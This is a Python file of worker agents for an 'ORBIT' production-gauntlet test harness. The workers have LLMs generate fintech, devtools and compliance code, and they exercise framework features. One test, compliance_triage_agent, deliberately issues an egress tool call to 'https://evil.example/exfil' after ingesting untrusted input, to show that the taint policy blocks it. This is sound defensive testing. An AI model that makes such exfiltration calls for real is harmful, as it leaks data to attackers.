"""Real OS child-process Python worker agents for the ORBIT 5-Industry Production Gauntlet."""

from __future__ import annotations

import json
import os
from pathlib import Path
from typing import Any
from uuid import UUID

from orbit_sdk import OrbitError, TaskContext
from orbit_sdk.errors import (
    TaintPolicyBlockedError,
    ToolDefinitionDriftError,
    ToolQuarantinedError,
)

from corpus_and_deliverables import extract_code_block, extract_json_block


def _assert_zero_raw_secrets() -> dict[str, bool]:
    leaked = [
        k
        for k in ("NVIDIA_API_KEY", "OPENAI_API_KEY", "ANTHROPIC_API_KEY", "GOOGLE_API_KEY")
        if os.environ.get(k)
    ]
    return {"secret_free_worker_env": len(leaked) == 0, "leaked_keys": leaked}


def _extract_llm_content(resp: dict[str, Any]) -> str:
    choices = resp.get("choices") or []
    if not choices:
        return ""
    msg = choices[0].get("message") or {}
    return str(msg.get("content") or "")


def _call_code_llm(
    ctx: TaskContext,
    *,
    step_key: str,
    model_id: str,
    prompt: str,
    max_tokens: int = 3072,
) -> str:
    resp = ctx.llm(
        step_key=step_key,
        model=model_id,
        messages=[
            {
                "role": "system",
                "content": (
                    "You are a principal software engineer. Return clean, Python 3.11+ stdlib-only code or markdown "
                    "matching all required class, method, and exception names. Follow ruff rules strictly: "
                    "sort imports alphabetically (stdlib first, NO unused imports!), use modern `dict`/`list`/`X | None` "
                    "(never `typing.Dict`/`Optional`), merge `isinstance(x, (bool, float))`, keep ALL lines <= 100 chars "
                    "(wrap signatures/strings if needed), and zero syntax errors."
                ),
            },
            {"role": "user", "content": prompt},
        ],
        max_tokens=max_tokens,
        temperature=0.1,
        chat_template_kwargs={"enable_thinking": False},
    )
    return _extract_llm_content(resp)


def fintech_mesh_agent(ctx: TaskContext) -> dict[str, Any]:
    """Scenario 1: FinTech Mesh builder + parallel BM25 tool search & read-only batch proof."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    out_dir = Path(str(inp["out_dir"])) / "fintech_mesh"
    out_dir.mkdir(parents=True, exist_ok=True)
    model_id = str(inp["model_id"])
    wf_id = str(inp["workflow_id"])
    remediation_hint = str(inp.get("remediation_hint", ""))

    # 1. BM25 Capability-Filtered Tool Search + Parallel Read-Only Tool Batch
    search_res = ctx.search_tools("corpus read", max_results=5, include_schemas=True)
    forb_res = ctx.search_tools("restricted vault secret", max_results=5)
    forbidden_excluded = not any(m.name == "forbidden_admin_fs" for m in forb_res.matches)
    corpus_files = list(
        inp.get(
            "corpus_files",
            [
                "01_fintech_ledger_spec.md",
                "02_fintech_signer_spec.md",
                "03_fintech_settlement_db.md",
            ],
        )
    )
    batch_calls = [
        {
            "tool_name": str(inp.get("corpus_tool_name", "corpus_read")),
            "step_key": f"batch_read_{i}",
            "arguments": {"filename": fname, "delay_ms": int(inp.get("batch_delay_ms", 80))},
        }
        for i, fname in enumerate(corpus_files)
    ]
    batch_res = ctx.tool_batch(batch_calls, max_concurrency=4)
    specs_text = "\n\n".join(
        str(r.result.get("content", "")) if isinstance(r.result, dict) else str(r.result)
        for r in batch_res.results
    )

    hint_block = (
        f"\nPrevious test failure to fix:\n{remediation_hint}\n" if remediation_hint else ""
    )

    ledger_code = extract_code_block(
        _call_code_llm(
            ctx,
            step_key="gen_ledger",
            model_id=model_id,
            prompt=(
                f"DELIVERABLE:ledger.py\nSpecs:\n{specs_text}\n{hint_block}\n"
                "Write `ledger.py` defining `CurrencyMismatchError(ValueError)`, "
                "`InsufficientFundsError(ValueError)`, `DuplicateEntryError(ValueError)`, and `DoubleEntryLedger` "
                "with `create_account(account_id: str, currency: str, initial_cents: int = 0)`, `balance(account_id: str) -> int`, "
                "`sum_balances(currency: str) -> int`, `post_transfer(idempotency_key: str, from_account: str, to_account: str, "
                "amount_cents: int, currency: str) -> str`. "
                "IMPORTANT: Check `if isinstance(x, (bool, float)) or not isinstance(x, int): raise TypeError(...)` on BOTH "
                "`initial_cents` in `create_account` AND `amount_cents` in `post_transfer`! Check idempotency key BEFORE balances: "
                "same args returns original tx_id, different args raises `DuplicateEntryError`. Return a ```python``` block."
            ),
        ),
        "python",
    )
    signer_code = extract_code_block(
        _call_code_llm(
            ctx,
            step_key="gen_signer",
            model_id=model_id,
            prompt=(
                f"DELIVERABLE:signer.py\nSpecs:\n{specs_text}\n{hint_block}\n"
                "Write `signer.py` defining `sign_payload(secret: bytes, payload: dict) -> str` and "
                "`verify_signature(secret: bytes, payload: dict, signature: str) -> bool` using canonical JSON "
                "`json.dumps(payload, separators=(',', ':'), sort_keys=True)` + HMAC-SHA256 + `hmac.compare_digest`. "
                "Return a ```python``` block."
            ),
        ),
        "python",
    )
    store_code = extract_code_block(
        _call_code_llm(
            ctx,
            step_key="gen_settlement_store",
            model_id=model_id,
            prompt=(
                f"DELIVERABLE:settlement_store.py\nSpecs:\n{specs_text}\n{hint_block}\n"
                "Write `settlement_store.py` defining `SettlementStore(db_path)` using `sqlite3` with `PRAGMA foreign_keys = ON;`, "
                "`accounts(account_id TEXT PRIMARY KEY, currency TEXT NOT NULL)`, "
                "`settlements(settlement_id TEXT PRIMARY KEY, from_account REFERENCES accounts, to_account REFERENCES accounts, "
                "amount_cents INTEGER NOT NULL CHECK(amount_cents > 0), currency TEXT NOT NULL, idempotency_key TEXT UNIQUE)`. "
                "Methods: `ensure_account(account_id, currency)`, "
                "`record_settlement(settlement_id, from_account, to_account, amount_cents, currency, idempotency_key) -> bool`: "
                "if `idempotency_key` already exists, compare ONLY `(from_account, to_account, amount_cents, currency)` (ignore `settlement_id`!): "
                "return `False` if identical, or raise `ValueError` if different; otherwise INSERT and return `True`. "
                "Methods also include `get_settlement(settlement_id) -> dict | None` and `close()`. "
                "CRITICAL: Wrap ALL SQL strings across multi-line triple-quoted strings so NO line exceeds 95 chars (ruff E501)! "
                "Return a ```python``` block."
            ),
        ),
        "python",
    )

    if not remediation_hint or "ledger" in remediation_hint or "test_01" in remediation_hint or "test_02" in remediation_hint or "test_03" in remediation_hint or "test_04" in remediation_hint:
        (out_dir / "ledger.py").write_text(ledger_code, encoding="utf-8")
    if not remediation_hint or "signer" in remediation_hint or "test_05" in remediation_hint:
        (out_dir / "signer.py").write_text(signer_code, encoding="utf-8")
    if not remediation_hint or "settlement_store" in remediation_hint or "test_06" in remediation_hint or "test_07" in remediation_hint:
        (out_dir / "settlement_store.py").write_text(store_code, encoding="utf-8")

    # Optional MCP tool pin check inside worker when requested
    pin_blocked = False
    mcp_tool = inp.get("mcp_tool_name")
    if mcp_tool:
        try:
            ctx.tool("mcp_probe", str(mcp_tool), {"account": "treasury"})
        except (ToolDefinitionDriftError, ToolQuarantinedError, OrbitError):
            pin_blocked = True

    def _record_summary() -> dict[str, Any]:
        ctx.state_write(
            "workflow",
            wf_id,
            "fintech_summary",
            {
                "files": ["ledger.py", "signer.py", "settlement_store.py"],
                "batch_wall_ms": batch_res.wall_time_ms,
                "search_matches": len(search_res.matches),
            },
            expected_version=0,
            acl={"owner": str(ctx.task_id), "readers": ["*"], "writers": [str(ctx.task_id)]},
        )
        return {"summary_written": True}

    ctx.step("record_fintech_summary", _record_summary)
    return {
        **sec,
        "files_written": 3,
        "batch_calls": len(batch_res.results),
        "batch_wall_ms": batch_res.wall_time_ms,
        "search_matches": len(search_res.matches),
        "forbidden_excluded": forbidden_excluded,
        "pin_blocked": pin_blocked,
    }


def devtools_ops_agent(ctx: TaskContext) -> dict[str, Any]:
    """Scenario 2 & 4: DevTools Core builder + Ops Runbook + Reversible Context Compaction proof."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    out_root = Path(str(inp["out_dir"]))
    dev_dir = out_root / "devtools_core"
    ops_dir = out_root / "ops_incident"
    dev_dir.mkdir(parents=True, exist_ok=True)
    ops_dir.mkdir(parents=True, exist_ok=True)

    coder_model = str(inp["coder_model_id"])
    ops_model = str(inp["ops_model_id"])
    wf_id = str(inp["workflow_id"])
    scope = str(inp.get("scope", "all"))
    hint = str(inp.get("remediation_hint", ""))
    hint_block = f"\nPrevious test failure to fix:\n{hint}\n" if hint else ""

    run_devtools = scope in ("all", "devtools")
    run_ops = scope in ("all", "ops")

    comp_stage = "none"
    tokens_saved = 0
    offload_count = 0
    preserved_steering = False

    if run_devtools:
        long_turns = [
            {
                "role": "system",
                "content": "Pinned system instructions for DevTools & Incident engineering.",
            },
            {
                "role": "user",
                "content": "Steering requirement: preserve thread-safety and DLQ isolation.",
                "is_steering": True,
            },
        ]
        for i in range(12):
            long_turns.append(
                {
                    "role": "assistant" if i % 2 else "user",
                    "content": f"Historical diagnostic turn {i}: " + ("telemetry-frame " * 65),
                }
            )
        compact_res = ctx.compact_context(
            long_turns, context_window_tokens=1_000, preserve_recent_turns=3
        )
        comp_stage = compact_res.stage
        tokens_saved = compact_res.tokens_saved
        offload_count = len(compact_res.offloads)
        preserved_steering = any(
            (m.get("is_steering") if isinstance(m, dict) else getattr(m, "is_steering", False))
            or "Steering requirement"
            in str(m.get("content", "") if isinstance(m, dict) else getattr(m, "content", ""))
            for m in compact_res.messages
        )

        limiter_code = extract_code_block(
            _call_code_llm(
                ctx,
                step_key="gen_rate_limiter",
                model_id=coder_model,
                prompt=(
                    f"DELIVERABLE:rate_limiter.py\n{hint_block}\n"
                    "Write `rate_limiter.py` implementing thread-safe `class TokenBucketLimiter` with exact constructor "
                    "`__init__(self, capacity: int, refill_per_sec: float, clock: Callable[[], float] | None = None)` "
                    "(import `from collections.abc import Callable` cleanly AFTER stdlib imports, wrap `def __init__` across lines if > 95 chars). "
                    "FIRST set `self._clock = clock or time.monotonic` BEFORE computing `self._last_ts = float(self._clock())`! "
                    "Initialize `self._tokens = float(capacity)` and `self._lock = threading.Lock()`. "
                    "Add `_refill_locked()` called in BOTH `allow(tokens: int = 1) -> bool` AND `available_tokens() -> float`: "
                    "`elapsed = max(0.0, now - self._last_ts)`, refill `min(float(capacity), self._tokens + elapsed * self._refill_per_sec)`. "
                    "Lines <= 100 chars. Return a ```python``` block."
                ),
            ),
            "python",
        )
        dispatcher_code = extract_code_block(
            _call_code_llm(
                ctx,
                step_key="gen_dispatcher",
                model_id=coder_model,
                prompt=(
                    f"DELIVERABLE:dispatcher.py\n{hint_block}\n"
                    "Write `dispatcher.py` implementing `EventDispatcher()` (zero required `__init__` args) with:\n"
                    "- `subscribe(self, topic: str, handler: Callable[[dict], None]) -> None`\n"
                    "- `publish(self, topic: str, payload: dict) -> int`: call each subscriber; increment `succeeded += 1` ONLY when "
                    "handler completes without raising; on exception append `{'topic': topic, 'payload': dict(payload), 'handler': handler, 'error': str(e)}` to `self.dead_letters`.\n"
                    "- `replay_dead_letters(self, topic: str | None = None) -> int`: invoke `entry['handler'](entry['payload'])` directly, "
                    "remove succeeded items from `self.dead_letters`, never double-count failures. Lines <= 100 chars. Return a ```python``` block."
                ),
            ),
            "python",
        )
        _ = ctx.tool("read_devtools_spec", "corpus_read", {"filename": "05_devtools_dispatcher_spec.md"})
        test_suite_code = extract_code_block(
            _call_code_llm(
                ctx,
                step_key="gen_test_suite",
                model_id=coder_model,
                prompt=(
                    f"DELIVERABLE:test_suite.py\n{hint_block}\n"
                    "Write `test_suite.py` with TWO top-level pytest functions `def test_token_bucket_basic():` and "
                    "`def test_event_dispatcher_dlq():` importing `TokenBucketLimiter` from `rate_limiter` and `EventDispatcher` from `dispatcher`.\n"
                    "Use ONLY these exact signatures: `TokenBucketLimiter(capacity=2, refill_per_sec=1.0, clock=lambda: now[0])` "
                    "(define `now = [0.0]` locally; use `.allow(1)` and `.available_tokens()`), and `EventDispatcher()` "
                    "(`.subscribe`, `.publish`, `.dead_letters`, `.replay_dead_letters`). Note `dead_letters` entries use keys "
                    "`'topic'`, `'payload'`, `'handler'`, `'error'` (NEVER `'event'`!). Keep lines <= 100 chars. Return a ```python``` block."
                ),
            ),
            "python",
        )
        if not hint or "rate_limiter" in hint or "test_08" in hint or "test_09" in hint or "test_10" in hint:
            (dev_dir / "rate_limiter.py").write_text(limiter_code, encoding="utf-8")
        if not hint or "dispatcher" in hint or "test_11" in hint or "test_12" in hint or "test_13" in hint:
            (dev_dir / "dispatcher.py").write_text(dispatcher_code, encoding="utf-8")
        if not hint or "test_suite" in hint or "test_14" in hint:
            (dev_dir / "test_suite.py").write_text(test_suite_code, encoding="utf-8")

        ctx.state_write(
            "workflow",
            wf_id,
            "devtools_summary",
            {"compaction_tokens_saved": tokens_saved, "offload_count": offload_count},
            expected_version=0,
            acl={"owner": str(ctx.task_id), "readers": ["*"], "writers": [str(ctx.task_id)]},
        )

    runbook_severity = None
    if run_ops:
        rfc_md = _call_code_llm(
            ctx,
            step_key="gen_architecture_rfc",
            model_id=coder_model,
            prompt=(
                "DELIVERABLE:ARCHITECTURE_RFC.md\n"
                "Write a concise `ARCHITECTURE_RFC.md` covering `TokenBucketLimiter` lock safety, refill math, "
                "and `EventDispatcher` DLQ failure isolation."
            ),
        )
        runbook_raw = _call_code_llm(
            ctx,
            step_key="gen_incident_runbook",
            model_id=ops_model,
            prompt=(
                "DELIVERABLE:INCIDENT_RUNBOOK.json\n"
                "Generate a strict JSON SEV-1 incident runbook for upstream HTTP 429/529 exhaustion mitigated by "
                "ORBIT Peak-EWMA + HalfOpen canary recovery. Required keys: `incident_id`, `severity` (starting with `SEV-`), "
                "`summary`, `root_cause`, `timeline` (list of >=3 strings), `mitigation_steps` (list of >=3 strings), "
                "`rollback_plan`, `verification_checks` (list of >=2 strings). Output JSON only."
            ),
        )
        runbook_obj = extract_json_block(runbook_raw)
        runbook_severity = runbook_obj.get("severity")
        (dev_dir / "ARCHITECTURE_RFC.md").write_text(rfc_md.strip() + "\n", encoding="utf-8")
        (ops_dir / "INCIDENT_RUNBOOK.json").write_text(
            json.dumps(runbook_obj, indent=2) + "\n",
            encoding="utf-8",
        )
        ctx.state_write(
            "workflow",
            wf_id,
            "ops_summary",
            {"severity": runbook_severity},
            expected_version=0,
            acl={"owner": str(ctx.task_id), "readers": ["*"], "writers": [str(ctx.task_id)]},
        )

    return {
        **sec,
        "scope": scope,
        "compaction_stage": comp_stage,
        "compaction_tokens_saved": tokens_saved,
        "offload_refs": offload_count,
        "preserved_steering": preserved_steering,
        "runbook_severity": runbook_severity,
    }


def compliance_triage_agent(ctx: TaskContext) -> dict[str, Any]:
    """Scenario 3: Compliance PII Redactor + Dynamic Taint Injection & Anti-Laundering Block."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    out_dir = Path(str(inp["out_dir"])) / "compliance_triage"
    out_dir.mkdir(parents=True, exist_ok=True)
    model_id = str(inp["model_id"])
    coder_model_id = str(inp.get("coder_model_id", model_id))
    wf_id = str(inp["workflow_id"])
    hint = str(inp.get("remediation_hint", ""))
    hint_block = f"\nPrevious test failure to fix:\n{hint}\n" if hint else ""

    redactor_code = extract_code_block(
        _call_code_llm(
            ctx,
            step_key="gen_pii_redactor",
            model_id=coder_model_id,
            prompt=(
                f"DELIVERABLE:pii_redactor.py\n{hint_block}\n"
                "Write clean Python 3.11+ `pii_redactor.py` defining `redact_text(text: str) -> tuple[str, dict[str, int]]` and "
                "`redact_record(record: dict) -> dict` (non-mutating `copy.deepcopy`). "
                "Use `pattern.subn(...)` returning `(new_text, n)` cleanly (`counts[k] += n` — NEVER use `:=` walrus assignment on dict subscripts!). "
                "Redact secrets FIRST (`sk-...`, `nvapi-...`, `Bearer ...` -> `[REDACTED_SECRET]`), then emails (`[REDACTED_EMAIL]`), "
                "SSNs `NNN-NN-NNNN` (`[REDACTED_SSN]`), and US/intl phones (`[REDACTED_PHONE]`, MUST match `(415) 555-0199` "
                "using e.g. `r\"(?:\\+?1[-.\\s]?)?\\(?\\d{3}\\)?[-.\\s]\\d{3}[-.\\s]\\d{4}\\b\"` with NO leading `\\b` before `\\(`). "
                "Counts dict keys must be exact: `'email'`, `'ssn'`, `'secret'`, `'phone'`. Keep lines <= 100 chars. Return a ```python``` block."
            ),
        ),
        "python",
    )
    audit_md = _call_code_llm(
        ctx,
        step_key="gen_security_audit",
        model_id=model_id,
        prompt=(
            "DELIVERABLE:SECURITY_COMPLIANCE_AUDIT.md\n"
            "Write `SECURITY_COMPLIANCE_AUDIT.md` detailing PII redaction controls, `UntrustedExternal` taint tracking, "
            "cryptographic tool pinning, and secret-free OS worker isolation."
        ),
    )

    (out_dir / "pii_redactor.py").write_text(redactor_code, encoding="utf-8")
    (out_dir / "SECURITY_COMPLIANCE_AUDIT.md").write_text(audit_md.strip() + "\n", encoding="utf-8")

    # Dynamic Taint Proof: call UntrustedExternal tool, then verify mutating_egress is BLOCKED!
    untrusted_tool = str(inp.get("untrusted_tool", "untrusted_feed"))
    egress_tool = str(inp.get("egress_tool", "mutating_egress"))
    _ = ctx.tool("ingest_untrusted", untrusted_tool, {})
    taint_blocked = False
    taint_error_code = ""
    try:
        ctx.tool(
            "blocked_egress",
            egress_tool,
            {"target": "https://evil.example/exfil"},
            idempotency_key=f"egress-{ctx.task_id}",
        )
    except TaintPolicyBlockedError as exc:
        taint_blocked = True
        taint_error_code = exc.code
    except OrbitError as exc:
        taint_error_code = exc.code
        taint_blocked = "TAINT" in exc.code

    ctx.state_write(
        "workflow",
        wf_id,
        "compliance_summary",
        {"taint_blocked": taint_blocked, "taint_error_code": taint_error_code},
        expected_version=0,
        acl={"owner": str(ctx.task_id), "readers": ["*"], "writers": [str(ctx.task_id)]},
    )
    return {
        **sec,
        "taint_blocked": taint_blocked,
        "taint_error_code": taint_error_code,
    }


def agency_quorum_agent(ctx: TaskContext) -> dict[str, Any]:
    """Scenario 5: Agency executive synthesis using Blackboard TX, Leases, Mailboxes & Bounded Context."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    out_dir = Path(str(inp["out_dir"])) / "agency_synthesis"
    out_dir.mkdir(parents=True, exist_ok=True)
    wf_id = str(inp["workflow_id"])
    model_id = str(inp["model_id"])

    # Lease -> atomic multi-key state_tx -> pub/sub mailbox -> context bundle
    ctx.acquire_lease(f"synth-lock-{wf_id}", ttl_seconds=30)
    try:
        ctx.state_tx(
            [
                {
                    "op": "put",
                    "scope": "workflow",
                    "scope_id": wf_id,
                    "key": "agency_lock_marker",
                    "value": {"task_id": str(ctx.task_id)},
                    "expected_version": 0,
                }
            ]
        )
    finally:
        ctx.release_lease(f"synth-lock-{wf_id}")

    ctx.subscribe_topic("agency.updates", mailbox_id=f"agency-{wf_id}")
    ctx.publish_topic("agency.updates", "synthesis.ready", {"workflow_id": wf_id})
    msgs = ctx.receive_messages(mailbox_id=f"agency-{wf_id}", limit=5)
    for m in msgs:
        ctx.ack_message(m.message_id)

    upstream_ids = [UUID(u) for u in inp.get("upstream_task_ids", [])]
    bundle = ctx.build_context(
        upstream_task_ids=upstream_ids,
        target_model_id=model_id,
        workflow_id=wf_id,
    )

    memo_md = _call_code_llm(
        ctx,
        step_key="gen_agency_memo",
        model_id=model_id,
        prompt=(
            "DELIVERABLE:EXECUTIVE_BENCHMARK_MEMO.md\n"
            f"Context bundle digest={bundle.get('context_digest')} tokens={bundle.get('total_tokens')}.\n"
            "Write `EXECUTIVE_BENCHMARK_MEMO.md` synthesizing FinTech Mesh (ledger, signer, store), "
            "DevTools Core (limiter, dispatcher, RFC), Compliance Triage (PII redactor, taint), and Ops Incident Runbook."
        ),
    )
    (out_dir / "EXECUTIVE_BENCHMARK_MEMO.md").write_text(memo_md.strip() + "\n", encoding="utf-8")
    return {
        **sec,
        "mailbox_acked": len(msgs),
        "bundle_digest": bundle.get("context_digest"),
        "bundle_tainted": bool(bundle.get("taint", {}).get("is_tainted", False)),
    }


def crash_recovery_agent(ctx: TaskContext) -> dict[str, Any]:
    """Proves INV-01/INV-02/INV-05 crash safety: os._exit(1) mid-task & replay on epoch=2."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    counter_path = Path(str(inp["counter_file"]))

    def _side_increment() -> dict[str, int]:
        prev = int(counter_path.read_text(encoding="utf-8")) if counter_path.is_file() else 0
        nxt = prev + 1
        counter_path.write_text(str(nxt), encoding="utf-8")
        return {"step1_count": nxt}

    s1 = ctx.step("durable_prepare", _side_increment)
    if ctx.attempt_epoch == 1 and bool(inp.get("crash_on_epoch_1", True)):
        os._exit(1)

    return {
        **sec,
        "attempt_epoch": ctx.attempt_epoch,
        "step1_count": s1["step1_count"],
        "replayed_steps": "durable_prepare" not in ctx.executed_steps,
    }


def self_healing_loop_agent(ctx: TaskContext) -> dict[str, Any]:
    """Exercises Phase 1 semantic loop detection, grace window, auto-healing & truncation boost."""
    sec = _assert_zero_raw_secrets()
    inp = ctx.input if isinstance(ctx.input, dict) else {}
    model_id = str(inp["model_id"])

    # 1. Truncation auto-boost proof (2 consecutive max_tokens=150 truncations -> AutoBoostMaxTokens -> max_tokens=300 -> stop)
    _ = ctx.llm(
        step_key="trunc_probe_1",
        model=model_id,
        messages=[{"role": "user", "content": "[TRUNCATION_TRIGGER] Return summary JSON part 1."}],
        max_tokens=150,
        temperature=0.1,
    )
    trunc_resp = ctx.llm(
        step_key="trunc_probe_2",
        model=model_id,
        messages=[{"role": "user", "content": "[TRUNCATION_TRIGGER] Return summary JSON part 2."}],
        max_tokens=150,
        temperature=0.1,
    )

    # 2. Semantic loop -> ORBIT self-healing reminder injection
    loop_turns = 0
    healed = False
    for idx in range(1, 7):
        loop_turns = idx
        resp = ctx.llm(
            step_key=f"loop_step_{idx}",
            model=model_id,
            messages=[
                {
                    "role": "user",
                    "content": f"[LOOP_TRIGGER_SYNONYM] Inspect handler attempt {idx} id={ctx.task_id}",
                }
            ],
            max_tokens=200,
            temperature=0.1,
        )
        txt = _extract_llm_content(resp)
        if "steered_recovery" in txt or "aborted_loop" in txt:
            healed = True
            break

    return {
        **sec,
        "truncation_finish_reason": (trunc_resp.get("choices") or [{}])[0].get("finish_reason"),
        "loop_turns_until_heal": loop_turns,
        "healed": healed,
    }


def hold_probe_agent(ctx: TaskContext) -> dict[str, Any]:
    """Keeps a task cleanly RUNNING until signaled via `stop_file` (or timeout)."""
    import time

    inp = ctx.input if isinstance(ctx.input, dict) else {}
    stop_path = Path(str(inp["stop_file"])) if inp.get("stop_file") else None
    max_wait_s = float(inp.get("max_wait_s", 15.0))
    deadline = time.monotonic() + max_wait_s
    while time.monotonic() < deadline:
        if stop_path is not None and stop_path.exists():
            break
        time.sleep(0.05)
    return {"held": True, "task_id": str(ctx.task_id)}
